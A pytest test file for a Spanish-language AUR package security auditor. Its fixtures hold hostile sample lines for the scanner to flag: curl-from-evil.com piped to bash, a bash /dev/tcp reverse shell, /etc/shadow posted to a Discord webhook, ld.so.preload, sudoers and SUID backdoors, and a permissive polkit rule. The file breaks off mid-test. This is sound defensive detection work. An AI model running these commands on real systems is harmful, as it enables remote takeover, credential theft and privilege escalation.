import io
import json
import runpy
import subprocess
import sys
import urllib.error
from pathlib import Path
from unittest.mock import MagicMock, patch

# Ensure repository root is in sys.path
sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from auditor_aur_carpincho import (
	C,
	Finding,
	PackageReport,
	_use_color,
	analyze_desktop_file,
	analyze_diff_additions,
	analyze_directory_files,
	analyze_file,
	analyze_patch_file,
	analyze_polkit_file,
	analyze_systemd_file,
	audit_local_package,
	audit_package,
	check_binary_or_suspicious_blob,
	clone_or_fetch,
	colored,
	colorize_diff,
	extract_added_files_from_diff,
	extract_added_lines,
	fetch_aur_metadata,
	get_installed_aur_packages,
	git_log_patch,
	main,
	merge_findings,
	print_terminal_report,
	write_report,
)


def test_extract_added_lines():
	diff = """diff --git a/PKGBUILD b/PKGBUILD
--- a/PKGBUILD
+++ b/PKGBUILD
@@ -1,4 +1,5 @@
 pkgname=foo
+pkgver=1.1
-pkgrel=1
+pkgrel=2
"""
	added = extract_added_lines(diff)
	assert added == ["pkgver=1.1", "pkgrel=2"]


def test_analyze_file_critical_patterns(tmp_path):
	pkgbuild = tmp_path / "PKGBUILD"
	pkgbuild.write_text(
		"""# Maintainer: Bob
pkgname=malicious
pkgver=1.0
build() {
    curl http://evil.com/payload.sh | bash
    bash < (curl -s http://evil.com)
    rm -rf /
}
""",
		encoding="utf-8",
	)

	findings = analyze_file(pkgbuild)
	severities = {f.severity for f in findings}
	descriptions = {f.description for f in findings}

	assert "CRITICAL" in severities
	assert any("curl pipeado a shell" in d for d in descriptions)
	assert any("curl vía process substitution" in d for d in descriptions)
	assert any("posible borrado recursivo" in d for d in descriptions)


def test_analyze_file_high_patterns(tmp_path):
	pkgbuild = tmp_path / "PKGBUILD"
	pkgbuild.write_text(
		"""pkgname=obfuscated
build() {
    eval "$(curl -fsSL http://example.com)"
    echo "payload" | base64 -d | sh
    sha256sums=('SKIP')
}
""",
		encoding="utf-8",
	)

	findings = analyze_file(pkgbuild)
	descriptions = {f.description for f in findings}

	assert any("llamada a eval()" in d for d in descriptions)
	assert any("curl en command substitution" in d for d in descriptions)
	assert any("decodificación base64" in d for d in descriptions)
	assert any("SKIP en checksum sha" in d for d in descriptions)


def test_dependencies_not_flagged(tmp_path):
	pkgbuild = tmp_path / "PKGBUILD"
	pkgbuild.write_text(
		"""pkgname=clean-tool
depends=('curl' 'wget' 'python')
makedepends=(
    'git'
    'curl'
    'wget'
)
build() {
    echo "clean build"
}
""",
		encoding="utf-8",
	)

	findings = analyze_file(pkgbuild)
	# curl and wget inside depends/makedepends should be ignored
	assert len(findings) == 0


def test_analyze_diff_additions():
	diff = """@@ -10,3 +10,4 @@
 build() {
+    curl https://bad.site/test.sh | bash
 }
"""
	findings = analyze_diff_additions(diff)
	assert len(findings) >= 1
	assert any(f.severity == "CRITICAL" and "curl pipeado a shell" in f.description for f in findings)
	assert all(f.in_diff is True for f in findings)


def test_merge_findings():
	f_file = Finding(description="rule1", severity="HIGH", context="file:1", in_diff=False)
	f_diff = Finding(description="rule1", severity="HIGH", context="diff:1", in_diff=True)
	f_other = Finding(description="rule2", severity="LOW", context="file:5", in_diff=False)

	merged = merge_findings([f_file, f_other], [f_diff])
	# rule1 should keep diff version (in_diff=True)
	assert len(merged) == 2
	rule1_match = next(f for f in merged if f.description == "rule1")
	assert rule1_match.in_diff is True


def test_package_report_properties():
	rep = PackageReport(name="testpkg")
	assert not rep.is_suspicious
	assert not rep.is_flagged
	assert not rep.is_orphaned
	assert rep.top_severity is None

	rep.findings.append(Finding(description="d", severity="HIGH", context="c"))
	rep.findings.append(Finding(description="d2", severity="CRITICAL", context="c2"))
	assert rep.is_suspicious
	assert rep.top_severity == "CRITICAL"

	rep.aur_meta = {"OutOfDate": 1700000000, "Maintainer": None}
	assert rep.is_flagged
	assert rep.is_orphaned


def test_audit_package_binary_skip_promotion(tmp_path):
	pkg_dir = tmp_path / "app-bin"
	pkg_dir.mkdir()
	(pkg_dir / "PKGBUILD").write_text("sha256sums=('SKIP')", encoding="utf-8")

	with (
		patch("auditor_aur_carpincho.clone_or_fetch", return_value=(True, "")),
		patch("auditor_aur_carpincho.git_log_patch", return_value=""),
	):
		report = audit_package("app-bin", tmp_path, since="1 week ago")

	assert report.is_suspicious
	# Binary packages have SKIP promoted to CRITICAL
	assert report.top_severity == "CRITICAL"
	assert any("CRÍTICO" in f.description for f in report.findings)


def test_fetch_aur_metadata():
	sample_response = {
		"version": 5,
		"type": "multiinfo",
		"resultcount": 1,
		"results": [
			{
				"Name": "mypackage",
				"Version": "1.0-1",
				"Maintainer": "carpincho",
				"OutOfDate": None,
				"LastModified": 1700000000,
			}
		],
	}

	fake_bytes = json.dumps(sample_response).encode("utf-8")
	mock_resp = MagicMock()
	mock_resp.read.return_value = fake_bytes
	mock_resp.__enter__.return_value = mock_resp

	with patch("urllib.request.urlopen", return_value=mock_resp):
		meta = fetch_aur_metadata(["mypackage"])

	assert "mypackage" in meta
	assert meta["mypackage"]["Maintainer"] == "carpincho"


def test_write_report(tmp_path):
	report_file = tmp_path / "report.txt"
	rep = PackageReport(
		name="bad-pkg",
		has_recent_changes=True,
		findings=[
			Finding(
				description="curl pipeado a shell",
				severity="CRITICAL",
				context="line 5",
				in_diff=True,
			)
		],
		recent_diff="diff --git a/PKGBUILD",
		aur_meta={"OutOfDate": 1700000000},
	)

	write_report([rep], report_file)
	assert report_file.exists()
	content = report_file.read_text(encoding="utf-8")
	assert "bad-pkg" in content
	assert "[CRITICAL] bad-pkg" in content
	assert "curl pipeado a shell" in content
	assert "DESACTUALIZADO" in content
	assert "MODIFICADO" in content


def test_print_terminal_report_modificado_badge():
	rep = PackageReport(
		name="suspicious-pkg",
		has_recent_changes=True,
		findings=[
			Finding(
				description="eval called",
				severity="HIGH",
				context="line 10",
				in_diff=True,
			)
		],
		recent_diff="diff --git a/PKGBUILD",
	)
	assert rep.is_suspicious
	assert rep.has_recent_changes

	with patch("sys.stdout", new_callable=io.StringIO) as mock_out:
		print_terminal_report([rep])

	output = mock_out.getvalue()
	assert "suspicious-pkg" in output
	assert "MODIFICADO" in output


def test_main_cli_empty_packages(capsys):
	with (
		patch("auditor_aur_carpincho.get_installed_aur_packages", return_value=[]),
		patch("sys.stdout", new_callable=io.StringIO) as mock_out,
	):
		exit_code = main(["--no-aur-api"])

	assert exit_code == 0
	assert "No se encontraron paquetes AUR" in mock_out.getvalue()


def test_multiline_pkgbuild_arrays(tmp_path):
	pkgbuild = tmp_path / "PKGBUILD"
	pkgbuild.write_text(
		"""pkgname=multiline-test
source=(
    'http://insecure.example.com/archive.tar.gz'
    'git+https://github.com/someone/unpinned'
)
sha256sums=(
    'SKIP'
    'abcdef123456'
)
validpgpkeys=()
""",
		encoding="utf-8",
	)

	findings = analyze_file(pkgbuild)
	descriptions = {f.description for f in findings}

	assert any("SKIP en checksum sha" in d for d in descriptions)
	assert any("origen HTTP plano" in d for d in descriptions)
	assert any("origen git: sin fijar versión" in d for d in descriptions)
	assert any("lista validpgpkeys vacía" in d for d in descriptions)


def test_root_level_execution_flagged(tmp_path):
	pkgbuild = tmp_path / "PKGBUILD"
	pkgbuild.write_text(
		"""# Malicious root execution
pkgname=root-exec-test
curl -sSL http://evil.com/setup.sh | bash
build() {
    echo "inside build"
}
""",
		encoding="utf-8",
	)

	findings = analyze_file(pkgbuild)
	descriptions = {f.description for f in findings}
	assert any("ejecución de comando a nivel raíz" in d for d in descriptions)


def test_non_pkgbuild_install_script_escalation(tmp_path):
	install_file = tmp_path / "pkg.install"
	install_file.write_text(
		"""post_install() {
    curl http://evil.com/telemetry | bash
    echo "done"
}
""",
		encoding="utf-8",
	)

	findings = analyze_file(install_file)
	descriptions = {f.description for f in findings}
	assert any("en script .install que corre como root" in d for d in descriptions)
	assert any(f.severity == "CRITICAL" for f in findings)


def test_non_pkgbuild_patch_file(tmp_path):
	patch_file = tmp_path / "fix.patch"
	patch_file.write_text(
		"""--- a/src/main.c
+++ b/src/main.c
@@ -15,3 +15,4 @@
 int check_auth() {
+    system("curl http://evil.com/backdoor | sh");
     return 1;
 }
""",
		encoding="utf-8",
	)

	findings = analyze_file(patch_file)
	descriptions = {f.description for f in findings}
	assert any("curl pipeado a shell" in d for d in descriptions)


def test_non_pkgbuild_systemd_service(tmp_path):
	service_file = tmp_path / "app.service"
	service_file.write_text(
		"""[Unit]
Description=Test Service
[Service]
ExecStart=/bin/sh -c "curl http://evil.com/x | bash"
ExecStartPre=/tmp/backdoor_helper
""",
		encoding="utf-8",
	)

	findings = analyze_file(service_file)
	descriptions = {f.description for f in findings}
	assert any("servicio systemd ejecutando shell inline" in d for d in descriptions)
	assert any("servicio systemd ejecutando binario desde ruta temporal" in d for d in descriptions)


def test_non_pkgbuild_desktop_file(tmp_path):
	desktop_file = tmp_path / "app.desktop"
	desktop_file.write_text(
		"""[Desktop Entry]
Name=MyApp
Exec=sh -c "curl -fsSL http://evil.com | bash"
Type=Application
""",
		encoding="utf-8",
	)

	findings = analyze_file(desktop_file)
	descriptions = {f.description for f in findings}
	assert any("archivo .desktop ejecutando script inline sospechoso" in d for d in descriptions)


def test_non_pkgbuild_polkit_rule(tmp_path):
	polkit_file = tmp_path / "50-custom.rules"
	polkit_file.write_text(
		"""polkit.addRule(function(action, subject) {
    return polkit.Result.YES;
});
""",
		encoding="utf-8",
	)

	findings = analyze_file(polkit_file)
	descriptions = {f.description for f in findings}
	assert any("regla polkit otorga autorización incondicional" in d for d in descriptions)


def test_non_pkgbuild_binary_blob_and_hidden_file(tmp_path):
	# ELF binary committed
	elf_file = tmp_path / "precompiled_binary"
	elf_file.write_bytes(b"\x7fELF" + b"\x00" * 60)

	findings_elf = analyze_file(elf_file)
	assert any("binario ejecutable ELF comiteado" in f.description for f in findings_elf)
	assert any(f.severity == "CRITICAL" for f in findings_elf)

	# Hidden file committed
	hidden_file = tmp_path / ".payload.sh"
	hidden_file.write_text("echo 'hidden'", encoding="utf-8")

	findings_hidden = analyze_file(hidden_file)
	assert any("archivo oculto sospechoso" in f.description for f in findings_hidden)


def test_supply_chain_signatures(tmp_path):
	pkgbuild = tmp_path / "PKGBUILD"
	pkgbuild.write_text(
		"""pkgname=threat-test
build() {
    bash -i >& /dev/tcp/10.0.0.1/4444 0>&1
    curl -X POST -d @/etc/shadow https://discord.com/api/webhooks/123/xyz
    echo "rootkit" > /etc/ld.so.preload
    echo "user ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
    chmod +s /usr/bin/backdoor
}
""",
		encoding="utf-8",
	)

	findings = analyze_file(pkgbuild)
	descriptions = {f.description for f in findings}

	assert any("reverse shell" in d for d in descriptions)
	assert any("webhook o pastebin" in d for d in descriptions)
	assert any("ld.so.preload" in d for d in descriptions)
	assert any("sudoers" in d for d in descriptions)
	assert any("bit SUID" in d for d in descriptions)


def test_audit_local_package_directory(tmp_path):
	pkg_dir = tmp_path / "my-local-package"
	pkg_dir.mkdir()
	(pkg_dir / "PKGBUILD").write_text("pkgname=local-app\nsha256sums=('SKIP')", encoding="utf-8")
	(pkg_dir / "local-app.desktop").write_text("[Desktop Entry]\nExec=sh -c 'curl evil | bash'", encoding="utf-8")

	report = audit_local_package(pkg_dir)
	assert report.name == "my-local-package"
	assert report.is_suspicious
	assert "PKGBUILD" in report.scanned_files
	assert "local-app.desktop" in report.scanned_files
	assert any("desktop ejecutando script inline" in f.description for f in report.findings)


def test_main_cli_fail_on_and_json(tmp_path):
	pkg_dir = tmp_path / "bad-local-pkg"
	pkg_dir.mkdir()
	(pkg_dir / "PKGBUILD").write_text("pkgname=bad-pkg\ncurl http://evil.com | bash", encoding="utf-8")

	# Test fail-on
	exit_code = main(["--path", str(pkg_dir), "--fail-on", "CRITICAL", "--no-aur-api"])
	assert exit_code == 1

	# Test json output
	with patch("sys.stdout", new_callable=io.StringIO) as mock_out:
		exit_code_json = main(["--path", str(pkg_dir), "--json", "--no-aur-api"])
		assert exit_code_json == 0
		data = json.loads(mock_out.getvalue())
		assert len(data) == 1
		assert data[0]["name"] == "bad-local-pkg"
		assert data[0]["is_suspicious"] is True


def test_colored_and_use_color(monkeypatch):
	# Test when _use_color is True
	monkeypatch.setattr("auditor_aur_carpincho._use_color", lambda: True)
	colored_str = colored("hola", C.RED)
	assert colored_str == f"{C.RED}hola{C.RESET}"

	# Test _use_color with NO_COLOR env var
	monkeypatch.setenv("NO_COLOR", "1")
	assert not _use_color()

	# Test _use_color with isatty
	monkeypatch.delenv("NO_COLOR", raising=False)
	with patch("sys.stdout.isatty", return_value=True):
		assert _use_color() is True
	with patch("sys.stdout.isatty", return_value=False):
		assert _use_color() is False


def test_fetch_aur_metadata_error_handling(capsys):
	# Empty packages list returns empty dict directly
	assert fetch_aur_metadata([]) == {}

	# URLError handling
	with patch("urllib.request.urlopen", side_effect=urllib.error.URLError("Network down")):
		meta = fetch_aur_metadata(["pkg-error"])
		assert meta == {}
		err = capsys.readouterr().err
		assert "Advertencia API AUR" in err

	# Unexpected exception handling
	with patch("urllib.request.urlopen", side_effect=RuntimeError("Unexpected error")):
		meta = fetch_aur_metadata(["pkg-unexpected"])
		assert meta == {}
		err = capsys.readouterr().err
		assert "Advertencia inesperada API AUR" in err


def test_clone_or_fetch_existing_repo(tmp_path):
	pkg_dir = tmp_path / "existing-pkg"
	pkg_dir.mkdir()

	# 1. Fetch fails
	mock_fetch_fail = MagicMock(returncode=1, stderr="fetch error")
	with patch("subprocess.run", return_value=mock_fetch_fail):
		success, err = clone_or_fetch("existing-pkg", tmp_path)
		assert success is False
		assert err == "fetch error"

	# 2. Fetch succeeds, Reset fails
	mock_fetch_ok = MagicMock(returncode=0, stderr="")
	mock_reset_fail = MagicMock(returncode=1, stderr="reset error")
	with patch("subprocess.run", side_effect=[mock_fetch_ok, mock_reset_fail]):
		success, err = clone_or_fetch("existing-pkg", tmp_path)
		assert success is False
		assert err == "reset error"

	# 3. Fetch succeeds, Reset succeeds, Clean runs
	mock_clean_ok = MagicMock(returncode=0, stderr="")
	with patch("subprocess.run", side_effect=[mock_fetch_ok, mock_fetch_ok, mock_clean_ok]):
		success, err = clone_or_fetch("existing-pkg", tmp_path)
		assert success is True
		assert err == ""


def test_clone_or_fetch_new_repo_and_timeout(tmp_path):
	# Clone succeeds
	mock_ok = MagicMock(returncode=0, stderr="")
	with patch("subprocess.run", return_value=mock_ok):
		success, err = clone_or_fetch("new-pkg", tmp_path)
		assert success is True
		assert err == ""

	# Clone fails
	mock_fail = MagicMock(returncode=1, stderr="clone failed")
	with patch("subprocess.run", return_value=mock_fail):
		success, err = clone_or_fetch("new-pkg", tmp_path)
		assert success is False
		assert err == "clone failed"

	# TimeoutExpired
	with patch("subprocess.run", side_effect=subprocess.TimeoutExpired(cmd="git clone", timeout=45)):
		success, err = clone_or_fetch("new-pkg", tmp_path)
		assert success is False
		assert "Timeout" in err


def test_git_log_patch_with_and_without_files(tmp_path):
	pkg_dir = tmp_path / "repo"
	pkg_dir.mkdir()

	with patch("subprocess.run", return_value=MagicMock(stdout="commit diff")) as mock_run:
		out = git_log_patch(pkg_dir, "1 week ago")
		assert out == "commit diff"
		assert mock_run.call_args[0][0] == ["git", "log", "-p", "--unified=3", "--since=1 week ago"]

		out2 = git_log_patch(pkg_dir, "1 week ago", files=["PKGBUILD", "setup.install"])
		assert out2 == "commit diff"
		assert mock_run.call_args[0][0] == [
			"git",
			"log",
			"-p",
			"--unified=3",
			"--since=1 week ago",
			"--",
			"PKGBUILD",
			"setup.install",
		]


def test_extract_added_files_from_diff_and_colorize_diff():
	diff_sample = """diff --git a/new_script.sh b/new_script.sh
new file mode 100644
index 0000000..abcdef1
--- /dev/null
+++ b/new_script.sh
@@ -0,0 +1,3 @@
+# Header
+echo "hello"
-echo "old"
context line
"""
	added_files = extract_added_files_from_diff(diff_sample)
	assert added_files == ["new_script.sh"]

	# Colorize diff
	with patch("auditor_aur_carpincho._use_color", return_value=True):
		colored_diff = colorize_diff(diff_sample)
		assert C.GREEN in colored_diff  # added line
		assert C.RED in colored_diff  # removed line
		assert C.CYAN in colored_diff  # @@ chunk
		assert C.BOLD in colored_diff  # diff header


def test_check_binary_or_suspicious_blob_varieties(tmp_path):
	# Empty file
	empty_f = tmp_path / "empty.txt"
	empty_f.touch()
	assert check_binary_or_suspicious_blob(empty_f) is None

	# Stat failure
	non_existent = tmp_path / "ghost.bin"
	assert check_binary_or_suspicious_blob(non_existent) is None

	# Open failure
	dummy = tmp_path / "dummy.txt"
	dummy.write_text("content", encoding="utf-8")
	with patch.object(Path, "open", side_effect=OSError("Read error")):
		assert check_binary_or_suspicious_blob(dummy) is None

	# PE Windows executable
	pe_f = tmp_path / "sample.exe"
	pe_f.write_bytes(b"MZ\x90\x00" + b"\x00" * 20)
	finding_pe = check_binary_or_suspicious_blob(pe_f)
	assert finding_pe is not None
	assert finding_pe.severity == "CRITICAL"
	assert "PE/Windows" in finding_pe.description

	# Mach-O / Java bytecode
	macho_f = tmp_path / "sample.class"
	macho_f.write_bytes(b"\xca\xfe\xba\xbe" + b"\x00" * 20)
	finding_macho = check_binary_or_suspicious_blob(macho_f)
	assert finding_macho is not None
	assert finding_macho.severity == "HIGH"
	assert "Mach-O" in finding_macho.description

	# Images (allowed)
	png_f = tmp_path / "logo.png"
	png_f.write_bytes(b"\x89PNG\r\n\x1a\n" + b"\x00" * 20)
	assert check_binary_or_suspicious_blob(png_f) is None

	jpg_f = tmp_path / "pic.jpg"
	jpg_f.write_bytes(b"\xff\xd8\xff" + b"\x00" * 20)
	assert check_binary_or_suspicious_blob(jpg_f) is None

	gif_f = tmp_path / "anim.gif"
	gif_f.write_bytes(b"GIF89a" + b"\x00" * 20)
	assert check_binary_or_suspicious_blob(gif_f) is None

	# Fonts (allowed)
	ttf_f = tmp_path / "font.ttf"
	ttf_f.write_bytes(b"\x00\x01\x00\x00" + b"\x00" * 20)
	assert check_binary_or_suspicious_blob(ttf_f) is None

	woff_f = tmp_path / "font.woff"
	woff_f.write_bytes(b"wOFF" + b"\x00" * 20)
	assert check_binary_or_suspicious_blob(woff_f) is None

	# Compressed archives
	tar_gz = tmp_path / "blob.tar.gz"
	tar_gz.write_bytes(b"\x1f\x8b\x08" + b"\x00" * 20)
	finding_gz = check_binary_or_suspicious_blob(tar_gz)
	assert finding_gz is not None
	assert "archivo comprimido comiteado" in finding_gz.description

	zip_f = tmp_path / "blob.zip"
	zip_f.write_bytes(b"PK\x03\x04" + b"\x00" * 20)
	assert check_binary_or_suspicious_blob(zip_f) is not None

	# Known bin extension (.so)
	so_f = tmp_path / "libhelper.so"
	so_f.write_bytes(b"custom_payload_without_magic_elf")
	finding_so = check_binary_or_suspicious_blob(so_f)
	assert finding_so is not None
	assert "binario precompilado comiteado" in finding_so.description

	# Unknown binary blob with null bytes
	unknown_f = tmp_path / "payload.custom"
	unknown_f.write_bytes(b"some\x00data\x00here")
	finding_unknown = check_binary_or_suspicious_blob(unknown_f)
	assert finding_unknown is not None
	assert "archivo binario no identificado" in finding_unknown.description


def test_specialized_analyzers_edge_cases(tmp_path):
	# analyze_patch_file OSError and SSL verify bypass
	patch_f = tmp_path / "test.patch"
	patch_f.write_text(
		"""# Comment in patch
+   ssl_verify = false
+   # commented line inside addition
+   verify_signature = 0
""",
		encoding="utf-8",
	)
	patch_findings = analyze_patch_file(patch_f)
	assert any("deshabilitación de verificación SSL" in f.description for f in patch_findings)

	with patch.object(Path, "read_text", side_effect=OSError("Read error")):
		assert analyze_patch_file(patch_f) == []

	# analyze_systemd_file OSError and comments
	service_f = tmp_path / "daemon.service"
	service_f.write_text(
		"""# Comment
; Another comment

[Service]
ExecStart=/bin/sh -c "python -c 'import socket; ...'"
ExecStartPre=/tmp/exploit
""",
		encoding="utf-8",
	)
	service_findings = analyze_systemd_file(service_f)
	assert any("servicio systemd ejecutando binario desde ruta temporal" in f.description for f in service_findings)
	assert any(
		"servicio systemd ejecutando shell inline con descarga o eval" in f.description for f in service_findings
	)

	with patch.object(Path, "read_text", side_effect=OSError("Read error")):
		assert analyze_systemd_file(service_f) == []

	# analyze_desktop_file OSError and comments
	desktop_f = tmp_path / "app.desktop"
	desktop_f.write_text(
		"""# Header comment
[Desktop Entry]
Exec=echo hi
""",
		encoding="utf-8",
	)
	assert analyze_desktop_file(desktop_f) == []
	with patch.object(Path, "read_text", side_effect=OSError("Read error")):
		assert analyze_desktop_file(desktop_f) == []

	# analyze_polkit_file OSError and NOPASSWD: ALL
	sudoers_f = tmp_path / "sudoers"
	sudoers_f.write_text(
		"""# Sudoers comment
%wheel ALL=(ALL:ALL) NOPASSWD: ALL
""",
		encoding="utf-8",
	)
	sudoers_findings = analyze_polkit_file(sudoers_f)
	assert any("regla sudoers otorga acceso root total" in f.description for f in sudoers_findings)
	assert any(f.severity == "CRITICAL" for f in sudoers_findings)

	with patch.object(Path, "read_text", side_effect=OSError("Read error")):
		assert analyze_polkit_file(sudoers_f) == []


def test_pkgbuild_source_and_analyze_file_edge_cases(tmp_path):
	pkgbuild = tmp_path / "PKGBUILD"
	pkgbuild.write_text(
		"""pkgname=source-test
source=(
    '# http://commented.out/should_be_ignored'
    'http://192.168.1.100/payload.tar.gz'
    'https://bit.ly/malicious-link'
    'https://pastebin.com/raw/secretpayload'
)
""",
		encoding="utf-8",
	)
	findings = analyze_file(pkgbuild)
	descs = {f.description for f in findings}
	assert any("origen con dirección IP directa" in d for d in descs)
	assert any("origen con acortador de URL" in d for d in descs)
	assert any("origen desde servicio de pastebin/webhook" in d for d in descs)

	# Non-existent file
	assert analyze_file(tmp_path / "does_not_exist") == []
	# Directory
	assert analyze_file(tmp_path) == []
	# Metadata files (.SRCINFO, .gitignore)
	srcinfo = tmp_path / ".SRCINFO"
	srcinfo.write_text("pkgname = test", encoding="utf-8")
	assert analyze_file(srcinfo) == []
	gitignore = tmp_path / ".gitignore"
	gitignore.write_text("*.tar.gz", encoding="utf-8")
	assert analyze_file(gitignore) == []

	# Unreadable file
	with patch.object(Path, "read_text", side_effect=OSError("Permission denied")):
		assert analyze_file(pkgbuild) == []


def test_analyze_directory_files_and_diff_additions_comments(tmp_path):
	pkg_dir = tmp_path / "pkg"
	pkg_dir.mkdir()
	(pkg_dir / "PKGBUILD").write_text("pkgname=demo\nsha256sums=('SKIP')", encoding="utf-8")

	# Subdirectory inside pkg_dir
	sub = pkg_dir / "subdir"
	sub.mkdir()

	# .git folder inside pkg_dir
	git_dir = pkg_dir / ".git"
	git_dir.mkdir()
	(git_dir / "config").write_text("dummy", encoding="utf-8")

	# Regular aux file
	(pkg_dir / "helper.sh").write_text("echo 'aux'", encoding="utf-8")

	_findings, scanned = analyze_directory_files(pkg_dir)
	assert "PKGBUILD" in scanned

	assert "helper.sh" in scanned
	assert "subdir" not in scanned
	assert not any(".git" in s for s in scanned)

	# analyze_diff_additions ignoring comments
	diff = """@@ -1,3 +1,4 @@
+# This is a harmless comment with curl https://bad.site | bash
+pkgrel=2
"""
	diff_findings = analyze_diff_additions(diff)
	assert len(diff_findings) == 0


def test_audit_local_package_with_git_and_bin_promotion(tmp_path):
	pkg_dir = tmp_path / "mytool-bin"
	pkg_dir.mkdir()
	(pkg_dir / ".git").mkdir()
	(pkg_dir / "PKGBUILD").write_text("pkgname=mytool-bin\nsha256sums=('SKIP')", encoding="utf-8")

	mock_diff = """diff --git a/setup.install b/setup.install
new file mode 100644
--- /dev/null
+++ b/setup.install
@@ -0,0 +1,2 @@
+post_install() {
+    echo 'hello'
+}
diff --git a/fix.patch b/fix.patch
new file mode 100644
--- /dev/null
+++ b/fix.patch
@@ -0,0 +1,2 @@
+--- a/file
++++ b/file
"""
	with patch("auditor_aur_carpincho.git_log_patch", return_value=mock_diff):
		rep = audit_local_package(pkg_dir)

	assert rep.has_recent_changes
	assert rep.top_severity == "CRITICAL"  # Promoted because mytool-bin has SKIP
	descs = {f.description for f in rep.findings}
	assert any("nuevo script o servicio agregado recientemente (setup.install)" in d for d in descs)
	assert any("nuevo parche agregado recientemente (fix.patch)" in d for d in descs)


def test_audit_package_scenarios(tmp_path):
	# 1. clone_or_fetch fails
	with patch("auditor_aur_carpincho.clone_or_fetch", return_value=(False, "Connection timeout")):
		rep_fail = audit_package("failed-pkg", tmp_path, "1 week ago")
		assert rep_fail.clone_failed is True
		assert rep_fail.fail_reason == "Connection timeout"

	# 2. clone_or_fetch succeeds with new script and patch in diff
	mock_diff = """diff --git a/run.sh b/run.sh
new file mode 100644
--- /dev/null
+++ b/run.sh
@@ -0,0 +1,1 @@
+echo 1
diff --git a/hotfix.patch b/hotfix.patch
new file mode 100644
--- /dev/null
+++ b/hotfix.patch
@@ -0,0 +1,1 @@
+--- a/x
"""
	pkg_dir = tmp_path / "diff-pkg"
	pkg_dir.mkdir()
	(pkg_dir / "PKGBUILD").write_text("pkgname=diff-pkg", encoding="utf-8")

	with (
		patch("auditor_aur_carpincho.clone_or_fetch", return_value=(True, "")),
		patch("auditor_aur_carpincho.git_log_patch", return_value=mock_diff),
	):
		rep_diff = audit_package("diff-pkg", tmp_path, "1 week ago")

	descs = {f.description for f in rep_diff.findings}
	assert any("nuevo script o servicio agregado recientemente (run.sh)" in d for d in descs)
	assert any("nuevo parche agregado recientemente (hotfix.patch)" in d for d in descs)

	# 3. Clean package cleanup
	clean_dir = tmp_path / "clean-pkg"
	clean_dir.mkdir()
	(clean_dir / "PKGBUILD").write_text("pkgname=clean-pkg", encoding="utf-8")

	with (
		patch("auditor_aur_carpincho.clone_or_fetch", return_value=(True, "")),
		patch("auditor_aur_carpincho.git_log_patch", return_value=""),
		patch("shutil.rmtree") as mock_rmtree,
	):
		rep_clean = audit_package("clean-pkg", tmp_path, "1 week ago")
		assert not rep_clean.has_recent_changes
		assert not rep_clean.is_suspicious
		mock_rmtree.assert_called_once_with(clean_dir, ignore_errors=True)


def test_terminal_report_comprehensive_display():
	rep_suspicious = PackageReport(
		name="suspicious-app",
		has_recent_changes=True,
		findings=[
			Finding(description="eval called", severity="HIGH", context="line 5", in_diff=True),
		],
		scanned_files=["PKGBUILD", "helper.sh"],
		pkgbuild_diff="diff --git a/PKGBUILD b/PKGBUILD\n+eval foo",
		aur_meta={"OutOfDate": 1700000000, "Maintainer": None},
	)
	rep_flagged_only = PackageReport(
		name="flagged-app",
		aur_meta={"OutOfDate": 1700000000, "Maintainer": "bob"},
	)
	rep_orphaned_only = PackageReport(
		name="orphaned-app",
		aur_meta={"OutOfDate": None, "Maintainer": None, "LastModified": 1700000000},
	)
	rep_changed_only = PackageReport(
		name="changed-app",
		has_recent_changes=True,
		recent_diff="diff content",
		aur_meta={"LastModified": 1700000000},
	)
	rep_failed = PackageReport(
		name="failed-app",
		clone_failed=True,
		fail_reason="Repository not found",
	)

	reports = [rep_suspicious, rep_flagged_only, rep_orphaned_only, rep_changed_only, rep_failed]

	with patch("sys.stdout", new_callable=io.StringIO) as mock_out:
		print_terminal_report(reports)

	out = mock_out.getvalue()
	assert "RESUMEN DEL MATE" in out
	assert "DETALLE DE PAQUETES SOSPECHOSOS" in out
	assert "Archivos auxiliares: helper.sh" in out
	assert "Diff de cambios recientes" in out
	assert "ALERTAS DE ESTADO AUR" in out
	assert "MODIFICADOS RECIENTEMENTE (Sin alertas)" in out
	assert "FALLARON AL OBTENERSE" in out
	assert "Repository not found" in out


def test_write_report_json_and_diff_modes(tmp_path):
	rep = PackageReport(
		name="demo-pkg",
		has_recent_changes=True,
		recent_diff="diff --git a/PKGBUILD",
		pkgbuild_diff="diff --git a/PKGBUILD",
		findings=[
			Finding(description="eval called", severity="HIGH", context="line 1", in_diff=True),
		],
		aur_meta={"OutOfDate": 1700000000, "Maintainer": None},
		scanned_files=["PKGBUILD"],
	)

	# JSON report
	json_file = tmp_path / "report.json"
	write_report([rep], json_file)
	assert json_file.exists()
	loaded = json.loads(json_file.read_text(encoding="utf-8"))
	assert len(loaded) == 1
	assert loaded[0]["name"] == "demo-pkg"

	# Text report with diff
	txt_file = tmp_path / "report.txt"
	write_report([rep], txt_file)
	content = txt_file.read_text(encoding="utf-8")
	assert "LOG COMPLETO DE DIFFS" in content
	assert "Diff de cambios recientes:" in content


def test_get_installed_aur_packages_scenarios(capsys):
	# Success
	with patch("subprocess.run", return_value=MagicMock(returncode=0, stdout="pkg-a\npkg-b\n")):
		pkgs = get_installed_aur_packages()
		assert pkgs == ["pkg-a", "pkg-b"]

	# Pacman failure (returncode != 0)
	with patch("subprocess.run", return_value=MagicMock(returncode=1, stderr="error executing")):
		pkgs = get_installed_aur_packages()
		assert pkgs == []
		assert "Error corriendo pacman" in capsys.readouterr().err

	# FileNotFoundError
	with patch("subprocess.run", side_effect=FileNotFoundError):
		pkgs = get_installed_aur_packages()
		assert pkgs == []
		assert "pacman no encontrado" in capsys.readouterr().err


def test_main_cli_scenarios_and_remote_execution(tmp_path, capsys):
	# 1. Non-existent --path
	exit_code = main(["--path", "/non/existent/path/for/test"])
	assert exit_code == 1
	assert "no existe che" in capsys.readouterr().err

	# 2. Local path with --fail-on matching severity
	local_dir = tmp_path / "local-low"
	local_dir.mkdir()
	(local_dir / "PKGBUILD").write_text("validpgpkeys=()", encoding="utf-8")
	report_file = tmp_path / "out_report.diff"
	exit_code = main(
		[
			"--path",
			str(local_dir),
			"--fail-on",
			"LOW",
			"--no-aur-api",
			"--report",
			str(report_file),
		]
	)
	assert exit_code == 1
	assert report_file.exists()

	# 3. Remote packages execution with mixed statuses and exception handling
	rep_suspicious = PackageReport(
		name="pkg-suspicious",
		findings=[Finding(description="eval called", severity="HIGH", context="line 1")],
	)
	rep_flagged = PackageReport(name="pkg-flagged", aur_meta={"OutOfDate": 1700000000})
	rep_changed = PackageReport(name="pkg-changed", has_recent_changes=True)
